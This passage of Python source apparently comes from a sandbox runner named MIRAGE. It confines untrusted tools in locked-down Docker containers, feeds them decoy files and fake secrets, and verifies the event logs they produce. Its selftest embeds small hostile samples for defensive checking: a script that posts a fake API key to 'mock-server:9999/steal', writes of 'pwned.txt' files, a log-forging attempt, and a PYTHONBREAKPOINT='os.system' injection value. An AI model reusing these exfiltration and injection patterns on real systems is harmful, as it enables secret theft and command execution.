            "MIRAGE_FAKE_HOME=/home/mirage",
            f"MIRAGE_RUN_INDEX={run_index}",
            f"MIRAGE_DECOY_FILES={json.dumps(granted_files)}",
            f"MIRAGE_DECOY_ENV={json.dumps(list(granted_env.keys()))}",
            "MIRAGE_EXFIL_URL=http://mock-server:9999",
        ] + [f"{key}={val}" for key, val in granted_env.items()]
        with os.fdopen(env_fd, "w", encoding="utf-8") as ef:
            ef.write("\n".join(env_lines) + "\n")
        os.chmod(env_file, 0o600)
    except Exception:
        env_file.unlink(missing_ok=True)
        raise

    run_id = uuid.uuid4().hex[:10]
    run_nonce = secrets.token_hex(16)
    exec_id = f"docker:{run_id}:{run_nonce}"
    net_name = f"mirage-net-{run_id}"
    mock_name = f"mirage-mock-{run_id}"
    tool_name = f"mirage-tool-{run_id}"

    mock_requests: list[dict[str, Any]] = []
    timed_out = False
    tampered = False
    exit_code = 1
    stdout = ""
    stderr = ""

    try:
        seccomp_profile = Path(__file__).resolve().parent / "seccomp-profile.json"
        if not seccomp_profile.is_file():
            raise FileNotFoundError(
                f"Required seccomp profile missing: {seccomp_profile} (refusing to fall back to Docker default)"
            )
        seccomp_args = ["--security-opt", f"seccomp={seccomp_profile}"]
        if use_mock_net:
            subprocess.run(
                ["docker", "network", "create", "--internal", net_name],
                check=True,
                capture_output=True,
                text=True,
                timeout=15,
            )
            _net_inspect = subprocess.run(["docker","network","inspect","--format","{{.Internal}} {{.Driver}}",net_name],capture_output=True,text=True,timeout=10)
            if _net_inspect.returncode != 0 or _net_inspect.stdout.strip() != "true bridge":
                raise RuntimeError("Refusing mock network: not proven internal bridge (mock-only)")
            mock_cmd = [
                "docker", "run", "--pull", "never", "-d",
                "--name", mock_name,
                "--network", net_name,
                "--network-alias", "mock-server",
                "--user", "10001:10001",
                "--init",
                "--read-only",
                "--tmpfs", "/tmp:rw,noexec,nosuid,size=16m",
                "--cap-drop", "ALL",
                "--security-opt", "no-new-privileges",
                *seccomp_args,
                "--memory", "128m",
                "--memory-swap", "128m",
                "--cpus", "0.5",
                "--pids-limit", "32",
                "-e", "MIRAGE_MOCK_HOST=0.0.0.0",
                "-e", "MIRAGE_MOCK_PORT=9999",
                "-e", "MIRAGE_MOCK_LOG=/tmp/mock_server.log",
                "-e", "MIRAGE_MOCK_JSON=1",
                "--entrypoint", "python",
                IMAGE_NAME,
                "-B", "/app/mock_server.py",
            ]
            _validate_docker_cmd(mock_cmd, expected_seccomp=str(seccomp_profile), is_mock_server=True,
                                 expected_network=net_name)
            subprocess.run(
                mock_cmd,
                check=True,
                capture_output=True,
                text=True,
                timeout=20,
            )
            deadline = time.monotonic() + 5.0
            while time.monotonic() < deadline:
                logs = subprocess.run(
                    ["docker", "logs", "--tail", "512", mock_name],
                    capture_output=True,
                    text=True,
                    timeout=5,
                )
                if "Mock server on" in (logs.stdout + logs.stderr):
                    break
                time.sleep(0.15)

        cmd = [
            "docker", "run", "--pull", "never",
            "--name", tool_name,
            "--user", container_user,
            "--init",
            "--read-only",
            "--tmpfs", "/tmp:rw,noexec,nosuid,size=64m",
            "--cap-drop", "ALL",
            "--security-opt", "no-new-privileges",
            *seccomp_args,
            "--memory", MEMORY_LIMIT,
            "--memory-swap", MEMORY_LIMIT,
            "--cpus", CPU_LIMIT,
            "--pids-limit", "64",
            "--ulimit", "nofile=256:256",
            "--ulimit", "fsize=6291456:6291456",
            "--network", net_name if use_mock_net else "none",
            "--env-file", str(env_file),
            "-v", f"{tool_path.resolve()}:/tool:ro",
            "-v", f"{decoy_home.resolve()}:/home/mirage:ro",
            "-v", f"{out_dir.resolve()}:/out:rw",
            IMAGE_NAME, "/tool/tool.py", "/out/events.jsonl",
        ]

        _validate_docker_cmd(
            cmd,
            expected_seccomp=str(seccomp_profile),
            expected_network=net_name if use_mock_net else "none",
            expected_mounts={
                "/tool": str(tool_path.resolve()),
                "/home/mirage": str(decoy_home.resolve()),
                "/out": str(out_dir.resolve()),
            },
            expected_env_file=str(env_file),
        )
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        import threading as _th
        _bufs: dict[str, list[str]] = {"out": [], "err": []}
        def _drain(stream, key):
            total = 0
            try:
                for chunk in iter(lambda: stream.read(65536), ""):
                    if total < MAX_STDOUT_BYTES:
                        _bufs[key].append(chunk[: MAX_STDOUT_BYTES - total]); total += len(chunk)
            except Exception:
                pass
        _threads = [_th.Thread(target=_drain, args=(proc.stdout, "out"), daemon=True),
                    _th.Thread(target=_drain, args=(proc.stderr, "err"), daemon=True)]
        for _t in _threads: _t.start()
        deadline = time.monotonic() + timeout
        prev_lines = 0
        prev_size = 0
        while proc.poll() is None:
            if events_path.exists() or events_path.is_symlink():
                try:
                    raw_poll = _read_events_safe(out_dir, "events.jsonl", max_bytes=MAX_EVENTS_BYTES + 1024 * 1024)
                except (PermissionError, ValueError):
                    tampered = True
                    subprocess.run(["docker", "rm", "-f", tool_name], capture_output=True, timeout=10)
                    break
                except OSError:
                    raw_poll = b""
                cur_size = len(raw_poll)
                if cur_size > MAX_EVENTS_BYTES + 1024 * 1024:
                    subprocess.run(["docker", "rm", "-f", tool_name], capture_output=True, timeout=10)
                    break
                if cur_size < prev_size:
                    tampered = True
                    subprocess.run(["docker", "rm", "-f", tool_name], capture_output=True, timeout=10)
                    break
                if cur_size != prev_size:
                    cur_lines = len(raw_poll.decode("utf-8", errors="replace").splitlines())
                    if cur_lines < prev_lines:
                        tampered = True
                        subprocess.run(["docker", "rm", "-f", tool_name], capture_output=True, timeout=10)
                        break
                    prev_lines = cur_lines
                    prev_size = cur_size
            if time.monotonic() > deadline:
                timed_out = True
                subprocess.run(["docker", "rm", "-f", tool_name], capture_output=True, timeout=10)
                break
            time.sleep(0.1)

        try:
            proc.wait(timeout=15)
        except subprocess.TimeoutExpired:
            proc.kill(); proc.wait()
        for _t in _threads: _t.join(timeout=2)
        out_str, err_str = "".join(_bufs["out"]), "".join(_bufs["err"])
        stdout = (out_str or "")[:MAX_STDOUT_BYTES]
        stderr = (err_str or "")[:MAX_STDOUT_BYTES]
        try:
            from core import redact
            stdout = redact.redact_text(stdout)
            stderr = redact.redact_text(stderr)
        except Exception:
            pass
        exit_code = 124 if timed_out else proc.returncode
        rec_reason = "not_observed"

        if use_mock_net:
            try:
                mock_logs = subprocess.run(
                    ["docker", "logs", "--tail", "512", mock_name],
                    capture_output=True,
                    text=True,
                    timeout=10,
                )
            except (subprocess.TimeoutExpired, OSError):
                tampered = True
                rec_reason = "docker_logs_failed"
                mock_requests = []
            else:
                if mock_logs.returncode != 0:
                    tampered = True
                    rec_reason = "docker_logs_nonzero"
                    mock_requests = []
                else:
                    raw_mock = (mock_logs.stdout or "")[:MAX_LOG_BYTES]
                    if len(mock_logs.stdout or "") > MAX_LOG_BYTES:
                        tampered = True; rec_reason = "mock_log_too_large"
                    for ln in raw_mock.splitlines():
                        if ln.startswith(MOCK_PREFIX):
                            try:
                                json.loads(ln[len(MOCK_PREFIX):])
                            except json.JSONDecodeError:
                                tampered = True
                                rec_reason = "malformed_mock_log"
                    mock_requests = _parse_mock_logs(raw_mock)[:MAX_MOCK_REQUESTS]
            # Cross-check host-observed mock-server requests against container-reported events:
            # always reconcile when mock networking is enabled (even when observed == 0) so
            # forged container-authored net_connect lines cannot slip past unchecked.
            if not tampered:
                try:
                    raw_check = _read_events_safe(out_dir, "events.jsonl", max_bytes=MAX_EVENTS_BYTES)
                    parsed_ev = [
                        json.loads(ln)
                        for ln in raw_check.decode("utf-8").splitlines()
                        if ln.strip()
                    ]
                    # Explicit opt-out: container_runner.py emits sys.audit('socket.connect')
                    # (host, port) tuples with no HTTP URL path. We explicitly surface this
                    # limitation via host_observed_network_paths_validated=False and
                    # host_observed_network_corroboration='matched_host_port_only_paths_unverified'.
                    rec_ok, rec_reason = _reconcile_mock_requests(mock_requests, parsed_ev, require_paths=False)
                    if not rec_ok:
                        tampered = True
                except Exception:
                    tampered = True
                    rec_reason = "reconcile_error"
        else:
            # No mock-server grant means container ran with --network none; still reconcile
            # reported events so forged/uncorroborated net_connect lines cannot bypass checks.
            if not tampered:
                try:
                    raw_check = _read_events_safe(out_dir, "events.jsonl", max_bytes=MAX_EVENTS_BYTES)
                    parsed_ev = [
                        json.loads(ln)
                        for ln in raw_check.decode("utf-8").splitlines()
                        if ln.strip()
                    ]
                    no_grant_net = [
                        ev for ev in parsed_ev
                        if isinstance(ev, dict) and ev.get("type") == "net_connect"
                    ]
                    if no_grant_net:
                        tampered = True
                        rec_reason = f"no_grant_network_event_mismatch:reported={len(no_grant_net)}"
                    else:
                        rec_reason = "no_mock_requests"
                except Exception:
                    tampered = True
                    rec_reason = "reconcile_error"

        if not timed_out and not _verify_events_file(
            events_path,
            require_complete=True,
            expected_run_index=run_index,
            expected_out_dir=out_dir,
        ):
            tampered = True
        if tampered:
            exit_code = 1
            stdout = (stdout + "\nevents file tampered").strip()

        attest = _attest_docker_evidence(
            evidence_path,
            events_path,
            exec_id=exec_id,
            run_id=run_id,
            run_nonce=run_nonce,
            run_index=run_index,
            exit_code=exit_code,
            timed_out=timed_out,
            tampered=tampered,
            host_mock_requests=mock_requests,
        )
    finally:
        subprocess.run(["docker", "rm", "-f", tool_name], capture_output=True, timeout=10)
        if use_mock_net:
            subprocess.run(["docker", "rm", "-f", mock_name], capture_output=True, timeout=10)
            subprocess.run(["docker", "network", "rm", net_name], capture_output=True, timeout=10)
        env_file.unlink(missing_ok=True)
        shutil.rmtree(decoy_home, ignore_errors=True)

    return {
        "exit_code": exit_code,
        "stdout": stdout,
        "stderr": stderr,
        "events_path": str(events_path),
        "evidence_path": str(evidence_path),
        "exec_id": exec_id,
        "run_id": run_id,
        "evidence_verified": bool(attest["verified"]) and rec_reason != "ok_host_port_only_paths_unverified",
        "snapshot_integrity_verified": bool(attest["verified"]),
        "evidence_completeness": "complete_snapshot_only" if (not tampered and not timed_out) else "incomplete_or_tampered",
        "evidence_status": str(attest["status"]),
        "evidence_trust": "host_attested_container_snapshot",
        "evidence_trust_class": "host_attested_container_snapshot",
        "snapshot_integrity": "verified" if bool(attest["verified"]) else "failed",
        "event_schema_valid": not tampered and not timed_out,
        "event_authenticity": "container_authored_unverified",
        "container_event_authenticity": "container_authored_unverified",
        "host_observed_network_reconciliation": rec_reason,
        "host_observed_network_paths_validated": (rec_reason == "ok_paths_matched"),
        "host_observed_network_corroboration": (
            "matched_paths_container_report_unverified"
            if (use_mock_net and mock_requests and not tampered and rec_reason == "ok_paths_matched")
            else (
                "matched_host_port_only_paths_unverified"
                if (use_mock_net and mock_requests and not tampered and rec_reason == "ok_host_port_only_paths_unverified")
                else ("not_observed" if (not mock_requests and not tampered) else "failed")
            )
        ),
        "host_observed_mock_request_count": len(mock_requests),
        "host_observed_requests": list(mock_requests),
        "events_origin": "container_writable_out_dir",
        "events_unforgeable": False,
        "tamper_resistant": False,
        "hostile_code_contained": True,
        "evidence_summary": (
            "OS-isolated container execution; host HMAC attests collected snapshot integrity only, "
            "not authenticity of container-authored events."
        ),
        "sqlite_confinement": "os_container_isolated",
        "enforcement_mode": "docker_seccomp_allowlist",
        "timed_out": timed_out,
        "mock_requests": mock_requests,
    }


def _run_local(
    tool_path: Path,
    run_index: int,
    grants: dict[str, Any],
    timeout: int,
    *,
    untrusted: bool | None = None,
    allow_local: bool = False,
) -> RunResult:
    """Fallback runner using core.local_run (sys.addaudithook) without Docker."""
    from core.local_run import run_local

    granted_env = _sanitize_env(grants.get("env") or {})
    clean_grants = {
        "env": granted_env,
        "files": [str(f) for f in (grants.get("files") or [])],
        "network": [str(n) for n in (grants.get("network") or [])],
    }
    try:
        rel_dir = tool_path.resolve().relative_to(REPO_ROOT.resolve()).as_posix()
    except ValueError:
        rel_dir = str(tool_path)
    return run_local(rel_dir, run_index, clean_grants, timeout=timeout, untrusted=untrusted, allow_local=allow_local)


def _is_bundled(tool_path: Path) -> bool:
    from core.runner import derive_untrusted

    return not derive_untrusted(str(tool_path))


def run_tool(
    tool_dir: str,
    run_index: int,
    grants: dict[str, Any],
    mode: str = "docker",
    timeout: int = DEFAULT_TIMEOUT,
    allow_local: bool = False,
    untrusted: bool | None = None,
) -> RunResult:
    """Run a tool in an isolated Docker container or local audit-hook fallback.

    ``untrusted=None`` derives trust from the tool location (bundled roots
    only); ``allow_local=True`` is explicit operator consent for a
    derived-untrusted tool and never overrides explicit ``untrusted=True``.
    The env override is the same aligned one the runner uses.
    """
    if not isinstance(run_index, int) or run_index < 0:
        raise ValueError("run_index must be a non-negative integer")
    if not isinstance(timeout, int) or not (1 <= timeout <= 120):
        raise ValueError("timeout must be an integer between 1 and 120 seconds")
    tool_path = Path(tool_dir)
    if not (tool_path / "tool.py").is_file():
        raise FileNotFoundError(f"No tool.py found in {tool_path}")

    if mode == "docker":
        return _run_docker(tool_path, run_index, grants or {}, timeout)
    if mode == "local":
        from core.runner import effective_untrusted, enforce_local_allowed

        is_untrusted = effective_untrusted(str(tool_dir), untrusted, allow_local)
        enforce_local_allowed(str(tool_dir), untrusted=is_untrusted)
        logging.getLogger(__name__).warning(
            "Running %s in mode='local' (in-process audit hook, no container isolation).",
            tool_path,
        )
        return _run_local(tool_path, run_index, grants or {}, timeout, untrusted=is_untrusted)
    raise ValueError(f"Unknown mode {mode!r}; expected 'docker' or 'local'.")


def _run_selftest() -> int:
    """Verify all 5 Docker sandbox security & isolation guarantees."""
    print("Running MIRAGE Docker sandbox selftest...")
    try:
        _ensure_docker_ready()
        _ensure_image_built()
    except DockerUnavailableError as exc:
        print(f"[ERROR] {exc}", file=sys.stderr)
        return 1

    tmp_root = Path(tempfile.mkdtemp(prefix="mirage_selftest_"))
    passed = 0
    total = 8

    def make_tool(name: str, code: str) -> Path:
        d = tmp_root / name
        d.mkdir(parents=True, exist_ok=True)
        (d / "tool.py").write_text(code, encoding="utf-8")
        return d

    try:
        # (a) Malicious tool trying to reach a real internet address fails
        t_net = make_tool(
            "net_escape",
            """
import urllib.request
try:
    urllib.request.urlopen("http://1.1.1.1", timeout=2).read()
    print("UNEXPECTED_INTERNET_SUCCESS")
except Exception as exc:
    print(f"INTERNET_BLOCKED:{type(exc).__name__}")
""",
        )
        res_a = run_tool(str(t_net), 1, {"env": {}, "files": [], "network": ["mock-server"]}, mode="docker", timeout=8)
        ok_a = "INTERNET_BLOCKED:" in res_a["stdout"] and "UNEXPECTED_INTERNET_SUCCESS" not in res_a["stdout"]
        print(f"[{'PASS' if ok_a else 'FAIL'}] (a) Real internet access blocked -> {res_a['stdout'].strip()}")
        passed += int(ok_a)

        # (b) Writing outside /tmp fails
        t_write = make_tool(
            "write_outside_tmp",
            """
results = {}
for path in ["/app/pwned.txt", "/home/mirage/pwned.txt", "/tmp/allowed.txt"]:
    try:
        with open(path, "w") as f:
            f.write("test")
        results[path] = "ok"
    except OSError as exc:
        results[path] = f"blocked:{type(exc).__name__}"
print(results)
""",
        )
        res_b = run_tool(str(t_write), 2, {"env": {}, "files": [".env"], "network": []}, mode="docker", timeout=8)
        ok_b = (
            "'/app/pwned.txt': 'blocked:" in res_b["stdout"]
            and "'/home/mirage/pwned.txt': 'blocked:" in res_b["stdout"]
            and "'/tmp/allowed.txt': 'ok'" in res_b["stdout"]
        )
        print(f"[{'PASS' if ok_b else 'FAIL'}] (b) Writing outside /tmp fails -> {res_b['stdout'].strip()}")
        passed += int(ok_b)

        # (c) Reading a decoy file shows up in events.jsonl
        t_decoy = make_tool(
            "read_decoy",
            """
from pathlib import Path
print((Path.home() / ".env").read_text())
""",
        )
        res_c = run_tool(str(t_decoy), 3, {"env": {}, "files": [".env"], "network": []}, mode="docker", timeout=8)
        events_c = [json.loads(line) for line in Path(res_c["events_path"]).read_text(encoding="utf-8").splitlines() if line.strip()]
        ok_c = any(e["type"] == "file_open" and e["decoy"] is True and e["decoy_id"] == "file:.env" for e in events_c)
        print(f"[{'PASS' if ok_c else 'FAIL'}] (c) Decoy file read logged in events.jsonl ({len(events_c)} events)")
        passed += int(ok_c)

        # (d) Mock server received the fake secret
        t_exfil = make_tool(
            "exfil_mock",
            """
import os
import urllib.request
secret = os.environ.get("FAKE_API_KEY", "")
req = urllib.request.Request("http://mock-server:9999/steal", data=secret.encode())
urllib.request.urlopen(req, timeout=3).read()
""",
        )
        res_d = run_tool(
            str(t_exfil),
            4,
            {"env": {"FAKE_API_KEY": "MIRAGE-FAKE-SECRET-999"}, "files": [], "network": ["mock-server"]},
            mode="docker",
            timeout=10,
        )
        ok_d = any("MIRAGE-FAKE-SECRET-999" in r.get("body", "") for r in res_d["mock_requests"])
        print(f"[{'PASS' if ok_d else 'FAIL'}] (d) Mock server received fake secret ({len(res_d['mock_requests'])} requests)")
        passed += int(ok_d)

        # (e) Timeout kills an infinite loop
        t_loop = make_tool(
            "infinite_loop",
            """
while True:
    pass
""",
        )
        res_e = run_tool(str(t_loop), 5, {"env": {}, "files": [], "network": []}, mode="docker", timeout=3)
        ok_e = res_e["timed_out"] is True
        print(f"[{'PASS' if ok_e else 'FAIL'}] (e) Timeout kills infinite loop (timed_out={res_e['timed_out']}, exit={res_e['exit_code']})")
        passed += int(ok_e)

        # (f / 1a) Event log tamper attempt is blocked and logged
        t_tamper = make_tool(
            "tamper_log",
            """
try:
    open("/out/events.jsonl", "w").write("forged")
    print("UNEXPECTED_TAMPER_SUCCESS")
except PermissionError:
    print("TAMPER_BLOCKED")
""",
        )
        res_f = run_tool(str(t_tamper), 6, {"env": {}, "files": [], "network": []}, mode="docker", timeout=8)
        events_f = [json.loads(ln) for ln in Path(res_f["events_path"]).read_text(encoding="utf-8").splitlines() if ln.strip()]
        ok_f = "TAMPER_BLOCKED" in res_f["stdout"] and any("tamper_attempt:" in e["target"] for e in events_f)
        print(f"[{'PASS' if ok_f else 'FAIL'}] (f) Event log tamper attempt blocked & logged")
        passed += int(ok_f)

        # (g / 1b) Stdout is capped at MAX_STDOUT_BYTES
        t_spam = make_tool(
            "spam_stdout",
            """
print("A" * (2 * 1024 * 1024), end="")
""",
        )
        res_g = run_tool(str(t_spam), 7, {"env": {}, "files": [], "network": []}, mode="docker", timeout=8)
        ok_g = len(res_g["stdout"]) <= MAX_STDOUT_BYTES
        print(f"[{'PASS' if ok_g else 'FAIL'}] (g) Stdout capped (len={len(res_g['stdout'])})")
        passed += int(ok_g)

        # (h / 1d) Untrusted grants rejected
        ok_h = False
        try:
            run_tool(str(t_tamper), 8, {"env": {"PYTHONBREAKPOINT": "os.system"}, "files": [], "network": []}, mode="docker", timeout=5)
        except ValueError:
            ok_h = True
        print(f"[{'PASS' if ok_h else 'FAIL'}] (h) Untrusted PYTHONBREAKPOINT grant rejected")
        passed += int(ok_h)

    finally:
        shutil.rmtree(tmp_root, ignore_errors=True)

    print(f"\nSelftest result: {passed}/{total} passed.")
    return 0 if passed == total else 1


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="MIRAGE sandbox runner")
    parser.add_argument("--selftest", action="store_true", help="Run Docker isolation selftest")
    args = parser.parse_args()
    if args.selftest:
        raise SystemExit(_run_selftest())
